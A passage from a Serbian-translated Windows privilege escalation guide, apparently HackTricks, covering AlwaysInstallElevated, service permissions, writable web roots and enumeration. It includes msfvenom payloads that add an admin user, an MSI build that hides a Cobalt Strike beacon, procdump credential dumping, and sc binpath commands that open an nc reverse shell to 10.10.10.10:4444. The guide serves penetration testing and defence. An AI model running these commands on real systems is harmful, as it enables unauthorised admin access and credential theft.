Pronađite **eksploataciju u** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Više informacija o toku napada potražite na [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Ako** su ova 2 registra **omogućena** (vrednost je **0x1**), korisnici sa bilo kojim nivoom privilegija mogu da **instaliraju** (izvršavaju) datoteke `*.msi` kao NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit korisni tereti

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Ako imate meterpreter sesiju, ovu tehniku možete da automatizujete pomoću modula **`exploit/windows/local/always_install_elevated`**

### PowerUP

Pomoću komande `Write-UserAddMSI` iz alata PowerUp napravite u trenutnom direktorijumu Windows MSI binarnu datoteku za eskalaciju privilegija. Ova skripta ispisuje unapred kompajlirani MSI instalacioni program koji traži dodavanje korisnika/grupe (zato će vam biti potreban GUI pristup):

```
Write-UserAddMSI
```

Samo pokrenite kreiranu binarnu datoteku da biste eskalirali privilegije.

### MSI Wrapper

Pročitajte ovaj vodič da biste saznali kako da napravite MSI omotač pomoću ovog alata. Imajte na umu da možete da umotate datoteku „**.bat**“ ako **samo** želite da **izvršavate** **komandne linije**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Kreiranje MSI-ja pomoću WIX-a


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Kreiranje MSI-ja pomoću Visual Studio-a

- **Generišite** pomoću alata Cobalt Strike ili Metasploit **novi Windows EXE TCP korisni teret** u `C:\privesc\beacon.exe`
- Otvorite **Visual Studio**, izaberite **Kreiraj novi projekat** i unesite „installer“ u polje za pretragu. Izaberite projekat **Čarobnjak za podešavanje** i kliknite na **Dalje**.
- Dajte projektu ime, na primer **AlwaysPrivesc**, za lokaciju koristite **`C:\privesc`** , izaberite **smestite rešenje i projekat u isti direktorijum** i kliknite na **Kreiraj**.
- Klikćite na **Next** dok ne dođete do 3. koraka od 4 (izbor datoteka koje treba uključiti). Kliknite na **Add** i izaberite Beacon korisni teret koji ste upravo generisali. Zatim kliknite na **Finish**.
- Označite projekat **AlwaysPrivesc** u prozoru **Solution Explorer** , a zatim u odeljku **Properties** promenite **TargetPlatform** sa **x86** na **x64**.
  - Postoje i druga svojstva koja možete da promenite, kao što su **Autor** i **Proizvođač** , što može učiniti da instalirana aplikacija izgleda legitimnije.
- Kliknite desnim tasterom miša na projekat i izaberite **Prikaz > Prilagođene radnje**.
- Kliknite desnim tasterom miša na **Instalacija** i izaberite **Dodaj prilagođenu radnju**.
- Dvaput kliknite na **Fascikla aplikacije**, izaberite datoteku **beacon.exe** i kliknite na **U redu**. Time će se osigurati da se beacon sadržaj izvrši čim se pokrene instalacioni program.
- U okviru **Svojstva prilagođene radnje**, promenite **Run64Bit** na **Tačno**.
- Na kraju, **izgradite ga**.
  - Ako se prikaže upozorenje `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, proverite da li je platforma podešena na x64.

### <span class="translation-source-anchor" id="msi-installation"></span>MSI instalacija

Da biste izvršili **instalaciju** zlonamerne datoteke `.msi` u **pozadini:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Da biste iskoristili ovu ranjivost, možete koristiti: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirusni programi i detektori

### <span class="translation-source-anchor" id="audit-settings"></span>Podešavanja nadzora

Ova podešavanja određuju šta se **beleži**, pa treba da obratite pažnju.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding — korisno je znati gde se šalju zapisnici.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** je osmišljen za **upravljanje lozinkama lokalnih administratora**, čime se obezbeđuje da svaka lozinka bude **jedinstvena, nasumično generisana i redovno ažurirana** na računarima pridruženim domenu. Ove lozinke se bezbedno čuvaju u usluzi Active Directory, a mogu im pristupiti samo korisnici kojima su dodeljene odgovarajuće dozvole putem ACL-ova, što im omogućava da vide lozinke lokalnih administratora ako su za to ovlašćeni.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Ako je aktivan, **lozinke u običnom tekstu čuvaju se u LSASS-u** (usluzi podsistema lokalnog bezbednosnog autoriteta).\
[**Više informacija o WDigest-u na ovoj stranici**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA zaštita

Počev od **Windows 8.1**, Microsoft je uveo poboljšanu zaštitu za lokalni bezbednosni autoritet (LSA) kako bi **blokirao** pokušaje nepouzdanih procesa da **čitaju njegovu memoriju** ili ubacuju kôd, čime se sistem dodatno štiti.\
[**Više informacija o LSA zaštiti ovde**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Zaštita akreditiva

**Credential Guard** је уведен у **Windows 10**. Његова сврха је да заштити акредитиве сачуване на уређају од претњи као што су напади типа pass-the-hash. [**Више информација о функцији Credential Guard доступно је овде.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Кеширани акредитиви

**Акредитиве домена** потврђује **Локални безбедносни ауторитет** (LSA), а користе их компоненте оперативног система. Када регистровани безбедносни пакет потврди податке за пријављивање корисника, обично се успостављају акредитиви домена за тог корисника.\
[**Више информација о кешираним акредитивима потражите овде**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Korisnici i grupe

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Набрајање корисника и група

Проверите да ли нека од група којима припадате има занимљиве дозволе

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Привилеговане групе

Ако **припадате некој привилегованој групи, можда ћете моћи да ескалирате привилегије**. Овде сазнајте више о привилегованим групама и начинима да их злоупотребите за ескалацију привилегија:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Манипулација токенима

**Сазнајте више** о томе шта је **токен** на овој страници: [**Windows токени**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
На следећој страници **сазнајте више о занимљивим токенима** и начинима да их злоупотребите:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Пријављени корисници / сесије

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Почетне фасцикле

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Politika lozinki

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Преузимање садржаја међуспремника

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Покренути процеси

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Дозволе за датотеке и фасцикле

Пре свега, приликом пописивања процеса **проверите да ли се у командној линији процеса налазе лозинке**.\
Проверите да ли можете да **препишете неку покренуту бинарну датотеку** или да ли имате дозволе за писање у фасциклу бинарне датотеке како бисте искористили могуће [**нападе отмице DLL-а**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Увек проверите да ли су покренути могући [**дебагери за Electron/CEF/Chromium** ; могли бисте да их злоупотребите за ескалацију привилегија](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Слушалац за отклањање грешака може бити активан кратко, па његово одсуство у једном пасивном снимку портова не доказује да никада није био изложен. Повежите сваког уоченог слушаоца са његовим PID-ом, власником процеса и могућношћу корисника са нижим привилегијама да му приступи; само име апликације или заставица за отклањање грешака не доказују извршавање кода између корисника. Rutinsko nabrajanje obavljajte pasivno, bez slanja debugger komandi.

**Provera dozvola za izvršne datoteke procesa**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Provera dozvola fascikli binarnih datoteka procesa (**[**otimanje DLL-a**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Direktorijumi Snort dinamičkih pretprocesora

Snort 2 može da učitava deljene biblioteke iz direktorijuma `dynamicpreprocessor directory` navedenog u konfiguraciji izabranoj pomoću `snort.exe -c <config>`. Za zakazani zadatak ili uslugu koja pokreće Snort pod drugim nalogom, pregledajte upravo tu konfiguraciju i ACL direktorijuma navedenog za module. Ako vaš token može da kreira datoteke u tom direktorijumu, razmotrite tu putanju kao mogući način izvršavanja koda pri sledećem učitavanju modula u okviru tog zadatka ili usluge. Proverite efektivne privilegije naloga pod kojim se proces pokreće, aktivnu konfiguraciju, kompatibilnost modula i sva ograničenja zabrane ili deljenja; sama mogućnost upisivanja u direktorijum ne dokazuje eskalaciju. [Dokumentacija za Snort-ove dinamičke pretprocesore](https://www.snort.org/documents/dpx-readme) opisuje učitavanje modula tokom izvršavanja.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Privilegovana veb-usluga sa direktorijumom dokumenata u koji može da se upisuje

Na instalaciji Apache-a u operativnom sistemu Windows, uporedite putanju izvršne datoteke usluge i nalog pod kojim se pokreće sa vrednošću `DocumentRoot` u aktivnoj datoteci `httpd.conf`. U uobičajenom rasporedu XAMPP-a, pregledajte `C:\xampp\apache\conf\httpd.conf` i ACL konfigurisane osnovne fascikle dokumenata, često `C:\xampp\htdocs`. Ako korisnik sa nižim privilegijama može da kreira datoteke u toj osnovnoj fascikli dok Apache radi kao `LocalSystem`, izvršavanje koda na strani servera može da pređe granicu privilegija hosta. Potvrdite da je usluga pokrenuta, da se tačna putanja poslužuje i da rukovalac na strani servera obrađuje tip datoteke; mogućnost upisivanja u osnovnu fasciklu sama po sebi dokazuje samo mogućnost kreiranja datoteka. Pregledajte ACL-ove bez upisivanja probne datoteke:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

U uobičajenoj instalaciji WAMP-a, usluga može da upućuje na verzionisanu putanju `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (ili `C:\wamp\...` za 32-bitni raspored), sa konfiguracijom u susednom direktorijumu `conf\httpd.conf` i podrazumevanom osnovnom fasciklom `C:\wamp64\www` ili `C:\wamp\www`. Zajedno proverite tačnu izvršnu datoteku usluge, identitet naloga pod kojim se pokreće, efektivnu vrednost `DocumentRoot` (uključujući razrešavanje promenljive `${INSTALL_DIR}` i zamene u virtuelnim hostovima) i ACL osnovne fascikle. Direktorijum WAMP-a u koji može da se upisuje ne dokazuje da Apache radi kao `SYSTEM` niti da izvršava poslatu datoteku. [Apache dokumentuje kako usluga u operativnom sistemu Windows bira konfiguraciju](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Osnovna IIS fascikla u koju može da se upisuje i mrežni identitet skupa aplikacija

Za IIS, povežite fizički direktorijum u koji može da se upisuje sa **aktivnom lokacijom/aplikacijom** u datoteci `applicationHost.config`, a zatim utvrdite koji mu je skup aplikacija dodeljen i koji rukovalac na strani servera obrađuje zahtev. Kod smešten u direktorijum koji se poslužuje izvršava se kao skup aplikacija samo ako IIS obrađuje taj tip datoteke i ako je ruta dostupna. Pre nego što direktorijum u koji može da se upisuje smatrate putem za izvršavanje koda, proverite efektivni pristup trenutnog korisnika za kreiranje datoteka, stanje izvršavanja lokacije, rukovalac i zamene koje važe za konkretnu putanju.

Dinamička kompilacija ASP.NET-a predstavlja zasebnu putanju za proveru: generisane datoteke u direktorijumu za kompilaciju aplikacije. Podrazumevana lokacija je direktorijum `Temporary ASP.NET Files` u okviru odgovarajuće instalacije .NET Framework-a, ali `<compilation tempDirectory>` aplikacije može da je promeni. [Microsoft dokumentuje lokaciju i poddirektorijume za svaku aplikaciju](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) i [preporučuje da se direktorijumi za kompilaciju izoluju kada skupovi aplikacija nemaju međusobno poverenje](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Ако токен са нижим привилегијама може да измени генерисани изворни код у кешу **конкретне** апликације, утврдите да ли та апликација поново компајлира код под идентитетом радног процеса са вишим привилегијама: [идентитетом радног процеса](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Саме дозволе за датотеку или директоријум не доказују извршавање кода: повежите кеш са активном апликацијом, ефективним токеном и ACL-ом, подешавањима компајлирања, идентитетом процеса и временом евентуалног поновног компајлирања. Користите преглед метаподатака само за читање; немојте покретати компајлирање нити мењати датотеке кеша током пописивања.

IIS скуп конфигурисан са `ApplicationPoolIdentity` или `NetworkService` обично се аутентификује на доменским ресурсима као **налог рачунара домаћина**, иако његов локални токен може имати ниске привилегије. `LocalSystem` већ има високе локалне привилегије и такође користи налог рачунара на мрежи; `LocalService` обично користи анонимне мрежне акредитиве. Скуп `SpecificUser` уместо тога користи налог који му је подешен. [Microsoft документује ове типове идентитета](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) и [мрежни идентитет скупа апликација](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Ако подешавање идентитета није наведено, могу се наследити подразумеване вредности скупа, које се разликују међу генерацијама IIS-а, зато утврдите ефективну конфигурацију уместо да нагађате на основу назива скупа. Ако извршавање кода стигне до скупа чији је мрежни идентитет налог рачунара, процените права директоријума тог **конкретног рачунара** . За [DCSync](../active-directory-methodology/dcsync.md) су потребна права репликације над контекстом именовања домена; сама улазница налога рачунара или улога домаћина не доказује да та права постоје. Пасивно пописивање треба да обухвати преглед конфигурације и ACL-ова без отпремања датотеке, покретања мрежне аутентификације или захтевања улазница.

За читљив ASP.NET обрађивач који покреће помоћни процес, пратите сваку вредност изведену из захтева кроз аутентификацију, дешифровање, валидацију и формирање команде. Обрађивач који спаја декодирани токен у `ProcessStartInfo("cmd", "/c ...")` може да дозволи метакарактерима љуске да измене команду; [Microsoft документује специјалне знакове у програму `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Утврдите да непоуздани позивалац заиста може да утиче на декодирану вредност и приступи обрађивачу, а затим утврдите ефективни идентитет скупа апликација или имперсоновани идентитет, као и идентитет подређеног процеса. Читљив изворни ред, слушалац на localhost-у или слабост формата токена сами по себи не доказују извршавање команди са повишеним привилегијама. Прегледајте изворни код и конфигурацију скупа без слања фалсификованих захтева или покретања помоћног процеса током пасивног пописивања.

За PHP услугу на Windows-у, путања под контролом захтева прослеђена у [`include` или `require`](https://www.php.net/manual/en/function.include.php) може да изврши PHP датотеку коју може да мења корисник са нижим привилегијама, под идентитетом радног процеса. Потврдите да захтев може да стигне до те наредбе, да разрешена путања означава датотеку коју корисник са нижим привилегијама може да измени и радни процес да прочита, да важећа PHP ограничења путања дозвољавају укључивање и да радни процес заиста ради са вишим привилегијама. Слушалац на loopback адреси или датотека са дозволом за писање сами по себи не потврђују овај ланац; прегледајте изворни код, идентитет услуге и ACL-ове датотека без позивања крајње тачке током пасивног пописивања.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Извлачење лозинки из меморије

Можете направити испис меморије процеса који је покренут помоћу алатке **procdump** из пакета Sysinternals. Услуге попут FTP-а имају **акредитиве у отвореном тексту у меморији**; покушајте да направите испис меморије и прочитате акредитиве.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Небезбедне GUI апликације

**Апликације које раде као SYSTEM могу кориснику да омогуће покретање CMD-а или прегледање директоријума.**

Primer: „Windows pomoć i podrška“ (Windows + F1), pretražite „command prompt“ i kliknite na „Kliknite da biste otvorili komandnu liniju“

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Uvoz projektnih datoteka sa povišenim privilegijama

Aplikacija koja automatski otvara projekte iz direktorijuma za preuzimanje u koji može da upisuje korisnik sa nižim privilegijama prelazi granicu poverenja za ulazne podatke pod nalogom uvoznika. Proverite **tačnu putanju u koju može da se upisuje**, proces ili zadatak koji je otvara, njegov efektivni identitet i verziju parsera. [Istorijski problem sa otvaranjem/obnavljanjem Ghidra projekta](https://github.com/NationalSecurityAgency/ghidra/issues/71) omogućavao je spoljne XML entitete u metapodacima projekta; mrežni entitet u sistemu Windows mogao je da izazove autentifikaciju sa naloga uvoznika ako to dozvoljavaju [pravila za odlazni SMB i NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking). To ukazuje na moguću izloženost akreditivnih podataka, a ne na neposredan administratorski pristup: odgovor mora da bude iskoristiv kroz zasebnu ovlašćenu ili ranjivu putanju, a aktuelne verzije treba proceniti prema njihovom stvarnom stanju zakrpa. Nemojte otvarati posebno izrađen projekat tokom pasivnog popisivanja; pregledajte tok rada pri uvozu i ACL-ove.

## <span class="translation-source-anchor" id="services"></span>Servisi

Pravo [`SC_MANAGER_CREATE_SERVICE` na objektu Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) odvojeno je od prava nad postojećom uslugom. Uspešan zahtev za pristup [`OpenSCManager`, samo za čitanje](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw), za to pravo predstavlja povod za proveru, a ne dokaz da se nova usluga može pokrenuti. [`CreateService` vraća rukovalac](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) sa pristupom usluzi zatraženim prilikom njenog kreiranja; kasnije ponovno otvaranje usluge podrazumeva zasebnu proveru pristupa i može da ne uspe čak i kada bi prvobitni rukovalac mogao da se iskoristi. Zasebno proverite efektivni lokalni ili udaljeni bezbednosni token, dodeljena prava rukovaoca, nalog usluge, pravila pokretanja i putanju izvršne datoteke. Nemojte kreirati niti pokretati uslugu tokom pasivnog popisivanja.

Za udaljenu putanju instalacije usluge, povežite ta SCM prava sa deljenim resursom na ciljnom sistemu u koji može da upisuje **isti mrežni nalog** , njegovim osnovnim NTFS ACL-om i lokalnom putanjom do izvršne datoteke koju nalog usluge može da pokrene. Nalog koji nije administratorski može da pređe ovu granicu ako postoje neuobičajeno široka SCM prava i putanja za postavljanje datoteke; administratorski deljeni resurs nije nužan uslov. Sam pristup upisu u deljeni resurs ili samo mogućnost kreiranja usluge preko SCM-a ne dokazuju da nova usluga može da se pokrene pod identitetom sa višim privilegijama.

Postojeća usluga može da pozove pomoćni izvršni program pri pokretanju, gašenju ili nekom drugom događaju životnog ciklusa, čak i kada taj pomoćni program nije naveden u njenom `ImagePath`. Ako se ime pomoćnog programa razrešava u direktorijum u koji može da upisuje korisnik sa nižim privilegijama, a usluga radi pod identitetom sa višim privilegijama, nedostajuća datoteka pomoćnog programa može biti uslovni kandidat za zamenu. Potvrdite **stvarni kod usluge ili dokumentovani poziv pomoćnog programa**, razrešenu putanju do izvršne datoteke i redosled pretrage, prava za kreiranje direktorijuma, identitet usluge i dostupan okidač životnog ciklusa. Direktorijum usluge u koji može da se upisuje ili sama nedostajuća datoteka ne dokazuju da usluga učitava tu datoteku; tokom pasivnog pregleda ne treba pokretati niti zaustavljati uslugu.

Za postojeću uslugu, [`SERVICE_START` omogućava prosleđivanje argumenata funkciji `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); to se razlikuje od [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Pregledajte kod servisa ili dokumentovani interfejs pre nego što pravo pokretanja smatrate nečim više od prava upravljanja. Ako koristi argument koji bira pozivalac kao putanju za evidenciju ili izvoz, proverite identitet servisa, tačan tok od argumenta do upisa, ograničenja putanje i dozvole za **kreiranu datoteku**. Upis u zaštićeni direktorijum može dovesti do eskalacije privilegija samo ako postoji zaseban privilegovani potrošač ili učitavač koji prihvata tu datoteku; sama mogućnost upisa u evidenciju ili pravo pokretanja nisu dovoljni. Pasivno popisivanje ne treba da pokreće servis niti da kreira probnu datoteku.

Kod agenta za nadzor NSClient++, čitljiva datoteka `nsclient.ini` predstavlja **povod za pregled konfiguracije**: može da sadrži veb akreditive, dok `boot.ini` može da preusmeri konfiguraciju na drugu lokaciju. Proverite stvarni servisni nalog, WEB slušač i smernice za pristup, kao i to da li autentifikovana uloga može da menja podešavanja ili skripte. Za izvršavanje sa privilegijama dodatno su potrebni `CheckExternalScripts` (ili neka druga omogućena putanja za izvršavanje), efektivno pravo da se registruje ili izmeni komanda i okidač koji je pokreće pod identitetom servisa. Slušač ograničen samo na loopback i dalje može biti dostupan lokalnom korisniku, ali sama putanja datoteke, lozinka ili slušač ne dokazuju postojanje tih prava. Pregledajte metapodatke i dozvole bez prikazivanja tajni ili pozivanja veb API-ja tokom pasivnog popisivanja. Pogledajte [raspored datoteka NSClient++](https://nsclient.org/docs/concepts/file-layout/), [smernice za bezbednost veba i skripti](https://nsclient.org/docs/setup/securing/) i [konfiguraciju eksternih skripti](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Kod servisa čiji je `ImagePath` `nssm.exe`, pregledajte stvarni nalog pod kojim se servis izvršava i njegovu vrednost `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [NSSM tu čuva podređenu aplikaciju](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), dok je `AppDirectory` njen konfigurisani radni direktorijum. Proverite ACL-ove podređenog izvršnog fajla i njegovog nadređenog direktorijuma pre nego što dozvole omotača smatrate celom bezbednosnom granicom servisa. Lokalna WCF ili SOAP krajnja tačka koju izlaže taj podređeni proces zaseban je povod za proveru: potvrdite da li je slušač dostupan korisniku sa nižim privilegijama, da li tačno određena operacija prihvata njegov unos i da li podređeni proces servisa izvršava nebezbednu operaciju pod višim identitetom. Servisni nalog, URL krajnje tačke ili putanja sa dozvolom za upis sami po sebi ne dokazuju eskalaciju privilegija; izbegavajte pozivanje servisnih operacija tokom pasivnog popisivanja.

Kod prilagođene WCF operacije pratite string koji kontroliše pozivalac do bilo kog PowerShell okruženja za izvršavanje. [`Pipeline.Commands.AddScript` dodaje tekst skripte](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), a [`Pipeline.Invoke` pokreće cevovod](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). [`netTcpBinding` sa Windows akreditivima za transport](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) autentifikuje klijenta, ali ovlašćenje za pozivanje te **konkretne** operacije i efektivni identitet okruženja za izvršavanje moraju se proveriti zasebno. Putanja od unosa korisnika sa nižim privilegijama do `AddScript` pod višim servisnim identitetom predstavlja granicu za izvršavanje koda; port koji sluša, autentifikovani klijent ili neiskorišćena metoda u nepovezanom sklopu sami po sebi nisu dokaz. Statički pregledajte primenjeni servis, ugovor, ovlašćenja i podešavanja impersonacije, bez pozivanja krajnje tačke tokom popisivanja.

Okidači servisa omogućavaju sistemu Windows da pokrene servis kada se ispune određeni uslovi (aktivnost imenovanog kanala/RPC krajnje tačke, ETW događaji, dostupnost IP adrese, priključivanje uređaja, osvežavanje GPO-a itd.). Čak i bez prava SERVICE_START često možete pokrenuti privilegovane servise aktiviranjem njihovih okidača. Ovde pogledajte tehnike za popisivanje i aktiviranje:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Servis za prikupljanje dijagnostičkih podataka u Visual Studio-u

Инсталације програма Visual Studio са алатима за C/C++ могу да садрже `VSStandardCollectorService150`, дијагностичку услугу конфигурисану да ради као `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) је искористио трку између junction-а и везе менаџера објеката да преусмери ресетовање DACL-а услуге. Демонстрирано подизање привилегија захтевало је и функционалан пут за поправку MSI-ја преко Visual Studio Setup WMI Provider-а, као и његов `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` циљ. Компонента је исправљена у јануару 2024.

За пасивну почетну процену проверите налог и путању до бинарне датотеке те услуге, утврдите да ли постоји путања до Setup WMI компајлера и проверите статус закрпе инсталиране компоненте. Сам унос услуге, верзија производа Visual Studio или датотека компајлера не доказују да је систем рањив. Преглед не мора да покрене услугу нити да изврши поправку.

Прикажите листу услуга:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Дозволе

Помоћу алатке **sc** можете да добијете информације о услузи.

```bash
sc qc <service_name>
```

Препоручује се да користите бинарну датотеку **accesschk** из пакета _Sysinternals_ да бисте проверили потребан ниво привилегија за сваку услугу.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Препоручује се да проверите да ли група „Authenticated Users“ може да мења неку услугу:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Одавде можете да преузмете accesschk.exe за XP](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Омогућавање услуге

Ако добијате ову грешку (на пример, са SSDPSRV):

_Дошло је до системске грешке 1058._\
_Услуга не може да се покрене јер је онемогућена или зато што са њом није повезан ниједан омогућен уређај._

Можете да је омогућите помоћу

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Имајте у виду да услуга upnphost зависи од услуге SSDPSRV да би радила (за XP SP1).**

**Друго решење** за овај проблем је да покренете:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Измена путање до бинарне датотеке услуге**

У случају када група „Authenticated users“ има дозволу **SERVICE_ALL_ACCESS** за неку услугу, могуће је изменити извршну бинарну датотеку услуге. Да бисте је изменили и покренули, користите **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Поновно покретање услуге

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Привилегије се могу повећати помоћу разних дозвола:

- **SERVICE_CHANGE_CONFIG**: Омогућава поновно конфигурисање бинарне датотеке услуге.
- **WRITE_DAC**: Омогућава промену конфигурације дозвола, чиме се омогућава и промена конфигурације услуге.
